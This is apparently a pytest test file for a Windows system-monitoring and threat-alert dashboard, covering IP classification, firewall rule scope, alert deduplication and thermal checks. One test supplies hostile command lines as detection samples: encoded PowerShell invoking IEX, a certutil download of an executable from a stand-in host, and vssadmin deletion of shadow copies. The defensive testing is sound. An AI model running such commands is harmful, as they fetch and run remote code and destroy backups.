"""sysdash.py / etwnet.py / thermal.py içindeki saf mantık (ağa ya da sisteme dokunmayan işlevler)."""
import re

import pytest

import etwnet
import sysdash
import thermal


# ---- adres sınıflama
@pytest.mark.parametrize("ip,cls", [
    ("8.8.8.8", "public"), ("192.168.1.10", "private"), ("10.0.0.1", "private"),
    ("100.100.1.2", "private"),            # Tailscale / CGNAT internet sayılmaz
    ("127.0.0.1", "loopback"), ("::1", "loopback"), ("0.0.0.0", "any"), ("::", "any"),
    ("169.254.3.4", "linklocal"), ("fe80::1%12", "linklocal"), ("224.0.0.251", "multicast"),
    ("::ffff:8.8.8.8", "public"), ("2606:4700::1111", "public"), ("saçma", "unknown"),
])
def test_ip_class(ip, cls):
    assert sysdash.ip_class(ip) == cls


def test_path_flags():
    assert sysdash.path_flags(r"C:\Users\x\AppData\Local\Temp\a.exe", "a.exe") == ["susp_path"]
    assert "masquerade" in sysdash.path_flags(r"C:\Users\x\Desktop\svchost.exe", "svchost.exe")
    assert sysdash.path_flags(sysdash.WINDIR + r"\system32\svchost.exe", "svchost.exe") == []
    assert sysdash.path_flags("", "svchost.exe") == []


# ---- güvenlik duvarı port / adres kapsamı
def test_port_match():
    assert sysdash._port_match("*", 80) and sysdash._port_match("", 80) and sysdash._port_match(None, 80)
    assert sysdash._port_match("80,443", 443) and sysdash._port_match("5000-5010, 22", 5005)
    assert not sysdash._port_match("80,443", 8080) and not sysdash._port_match("RPC", 135)


def test_has_port():
    assert sysdash._has_port("3389", 3389) and sysdash._has_port("1-1024", 445)
    assert not sysdash._has_port("Any", 445) and not sysdash._has_port("", 445)


@pytest.mark.parametrize("raddr,scope", [
    ("", "internet"), ("Any", "internet"), ("*", "internet"), ("0.0.0.0/0", "internet"),
    ("LocalSubnet", "lan"), ("192.168.1.0/24", "lan"), ("10.0.0.5-10.0.0.9", "lan"),
    ("100.64.0.0/10", "limited"), ("203.0.113.7", "limited"),
    ("100.64.0.0/10,LocalSubnet", "lan"), ("LocalSubnet,Any", "internet"),
])
def test_raddr_scope(raddr, scope):
    assert sysdash._raddr_scope(raddr) == scope


# ---- komut satırı kuralları
def test_cmd_rules_compile_and_flag_known_patterns():
    hits = lambda cmd: [desc for _, rx, desc in sysdash.CMD_RULES_C if rx.search(cmd)]  # noqa: E731
    b64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"
    for cmd in ("powershell -enc " + b64, "powershell.exe -NoP -EncodedCommand " + b64, "pwsh -nop -w hidden -e " + b64,
                "powershell.exe /enc " + b64, "powershell -EncodedC " + b64,
                r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ec ' + b64):
        assert any("kodlanmış" in d for d in hits(cmd)), cmd
    for cmd in ("powershell -ExecutionPolicy Bypass -File C:\\betikler\\yedekle_her_gece_calisir.ps1",
                "powershell -e kısa", "powershell.exe -NoProfile -Command Get-Process"):
        assert not any("kodlanmış" in d for d in hits(cmd)), cmd
    assert hits("certutil -urlcache -split -f http://x/a.exe a.exe")
    assert hits("vssadmin delete shadows /all /quiet")
    assert hits(r'"C:\Program Files\Git\cmd\git.exe" status') == []
    assert all(lvl in ("high", "warn", "info") for lvl, _, _ in sysdash.CMD_RULES_C)


# ---- uyarı tekilleştirme ve sınırlar
@pytest.fixture
def mon(monkeypatch):
    monkeypatch.setattr(sysdash, "persist_alert", lambda ev: None)     # alerts.jsonl'e yazma
    monkeypatch.setattr(sysdash, "NOTIFY", None)                       # Telegram'a gönderme
    monkeypatch.setattr(sysdash, "SUPPRESS", {})
    return sysdash.Monitor()


def test_alert_is_raised_once_per_key(mon):
    mon.add_alert(("masq", "a"), "high", "ilk", name="a.exe")
    mon.add_alert(("masq", "a"), "high", "tekrar", name="a.exe")
    mon.add_alert(("masq", "b"), "high", "başka", name="b.exe")
    assert [a["msg"] for a in mon.alerts] == ["ilk", "başka"]
    assert [a["id"] for a in mon.alerts] == [1, 2]


def test_alert_keys_are_bounded(mon, monkeypatch):
    monkeypatch.setattr(sysdash.Monitor, "ALERT_KEYS_MAX", 50)
    for i in range(500):
        mon.add_alert(("inpub", i), "warn", f"u{i}", name="x.exe")
    assert len(mon.alert_keys) <= 50
    assert ("inpub", 499) in mon.alert_keys and ("inpub", 0) not in mon.alert_keys


def test_cooldown_alert_repeats_only_after_cooldown(mon, monkeypatch):
    now = [1000.0]
    monkeypatch.setattr(sysdash.time, "time", lambda: now[0])
    mon.add_alert_cool(("hi", "cpu"), 900, "warn", "1")
    now[0] += 100
    mon.add_alert_cool(("hi", "cpu"), 900, "warn", "2")
    now[0] += 900
    mon.add_alert_cool(("hi", "cpu"), 900, "warn", "3")
    assert [a["msg"] for a in mon.alerts] == ["1", "3"]


def test_suppressed_alert_is_dropped(mon, monkeypatch):
    monkeypatch.setattr(sysdash, "SUPPRESS", {sysdash._sup_key("unsigned", "Tool.exe"): {}})
    mon.add_alert(("unsigned", "c:\\tool.exe"), "warn", "x", name="tool.exe")
    assert not mon.alerts


def test_event_ids_are_unique_across_threads(mon):
    import threading
    ts = [threading.Thread(target=lambda: [mon.add_event("x", "info", "m") for _ in range(300)]) for _ in range(8)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    ids = [e["id"] for e in mon.events]
    assert len(ids) == len(set(ids)) == 2400


def test_resource_alert_uses_settings(mon, monkeypatch):
    monkeypatch.setattr(sysdash.SETTINGS, "v", {**sysdash.SETTINGS.v, "cpu_pct": 60, "cpu_secs": 10, "mem_pct": 99})
    procs = {1: {"pid": 1, "name": "yük.exe", "cpu": 70.0, "mem": 1}}

    class VM:
        percent = 40.0
    mon.last_disk_chk = mon.last_leak_sample = 10 ** 12        # disk / sızıntı denetimini atla
    mon.watch_resources(1000.0, 65.0, VM, procs)
    assert not mon.alerts                                       # süre dolmadı
    mon.watch_resources(1011.0, 65.0, VM, procs)
    assert len(mon.alerts) == 1 and "%60" in mon.alerts[0]["msg"] and mon.alerts[0]["name"] == "yük.exe"


# ---- ters DNS önbelleği
def test_rdns_cache_is_bounded_and_retries_failures(monkeypatch):
    monkeypatch.setattr(sysdash, "RDNS", {})
    monkeypatch.setattr(sysdash, "_rdns_fail", {})
    monkeypatch.setattr(sysdash, "RDNS_MAX", 10)
    q = []
    monkeypatch.setattr(sysdash._rdns_q, "put", q.append)
    for i in range(25):
        sysdash.rdns(f"203.0.113.{i}")
    assert len(sysdash.RDNS) <= 10 and len(q) == 25
    sysdash.RDNS["198.51.100.1"] = ""                           # eski, sonuçsuz arama
    sysdash._rdns_fail["198.51.100.1"] = sysdash.time.time() - sysdash.RDNS_RETRY - 1
    assert sysdash.rdns("198.51.100.1") == "" and q[-1] == "198.51.100.1"
    n = len(q)
    sysdash.rdns("198.51.100.1")                                # hemen ardından yeniden kuyruğa girmez
    assert len(q) == n


# ---- ağ izleme yardımcıları
def test_prog_key_ignores_versions():
    a = etwnet.prog_key(r"C:\Program Files\WindowsApps\App_1.25.3131.0_x64\app.exe")
    b = etwnet.prog_key(r"C:\Program Files\WindowsApps\App_1.26.0.0_x64\app.exe")
    assert a == b


def test_entropy_and_packaged():
    assert etwnet._entropy("") == 0.0 and etwnet._entropy("aaaa") == 0.0
    assert etwnet._entropy("x7f9q2kd8zp1") > etwnet._entropy("google")
    assert etwnet.is_packaged(r"C:\Program Files\WindowsApps\x\y.exe") and not etwnet.is_packaged(r"C:\x\y.exe")
    assert not etwnet.is_packaged(r"C:\Users\kullanici\AppData\Local\Microsoft\WindowsApps\y.exe")


# ---- ısı ve güç
def test_limit_profile_and_classify():
    assert thermal.limit_profile([{"lim": 100}] * 3) == (None, False, None)        # yeterli ölçüm yok
    rows = [{"lim": 100}] * 30 + [{"lim": 60}] * 3
    base, static, spread = thermal.limit_profile(rows)
    assert base == 100 and not static and spread == 40
    assert thermal.limit_profile([{"lim": 80}] * 30)[:2] == (80, True)             # sabit güç profili sınırı
    assert thermal.classify({"lim": 60, "pf": 95, "cpu": 20}, 100) == (True, False)
    assert thermal.classify({"lim": 100, "pf": 50, "cpu": 90}, 100) == (False, True)
    assert thermal.classify({"lim": 80, "pf": 95, "cpu": 90}, 80) == (False, False)


# ---- güncelleme denetimi yalnızca Gozcu.exe'de
def test_update_check_only_in_exe(monkeypatch):
    def no_network(repo, **kw):
        raise AssertionError("kaynak koddan çalışırken GitHub'a bağlanılmamalı")

    monkeypatch.setattr(sysdash.updater, "fetch_latest", no_network)
    monkeypatch.setattr(sysdash, "FROZEN", False)
    assert sysdash.post_update_check({})["ok"] is False
    assert sysdash.post_update_install({})["ok"] is False and sysdash.UPD_INST["state"] == "idle"
    assert sysdash.api_version({})["frozen"] is False and sysdash.api_version({})["auto"] is False

    monkeypatch.setattr(sysdash, "FROZEN", True)
    monkeypatch.setattr(sysdash, "UPDATE", {"latest": "", "url": "", "checked": 0, "err": ""})
    monkeypatch.setattr(sysdash.updater, "fetch_latest",
                        lambda repo, **kw: {"tag": "v99.0.0", "assets": {},
                                            "url": f"https://github.com/{repo}/releases/tag/v99.0.0"})
    r = sysdash.post_update_check({})
    assert r["ok"] and r["newer"] and r["latest"] == "v99.0.0" and r["url"].endswith("v99.0.0")


# ---- sürüm numarası her yerde aynı
def test_version_matches_windows_version_info():
    import os
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, "version_info.txt"), encoding="utf-8") as f:
        txt = f.read()
    filevers = tuple(int(x) for x in re.search(r"filevers=\(([\d, ]+)\)", txt).group(1).split(","))
    want = tuple(int(x) for x in sysdash.VERSION.split("."))
    assert filevers[:len(want)] == want and not any(filevers[len(want):])
    assert f"'{sysdash.VERSION}.0'" in txt                       # FileVersion / ProductVersion metinleri


def test_changelog_has_section_for_current_version():
    import os
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, "CHANGELOG.md"), encoding="utf-8") as f:
        lines = f.read().splitlines()
    assert f"## v{sysdash.VERSION}" in lines        # sürüm notları bu başlıktan alınır (build-exe.yml)


def test_fwlog_dir_script_creates_folder_and_grants_mpssvc():
    s = sysdash.fwlog_dir_script(r"C:\Win's\System32\LogFiles\Firewall\pfirewall.log")
    assert r"$d='C:\Win''s\System32\LogFiles\Firewall'" in s       # tek tırnak kaçışı, dosya değil klasör
    assert "New-Item -ItemType Directory" in s
    assert "*S-1-5-80-3088073201-1464728630-1879813800-1107566885-823218052:(OI)(CI)M" in s   # NT SERVICE\MpsSvc
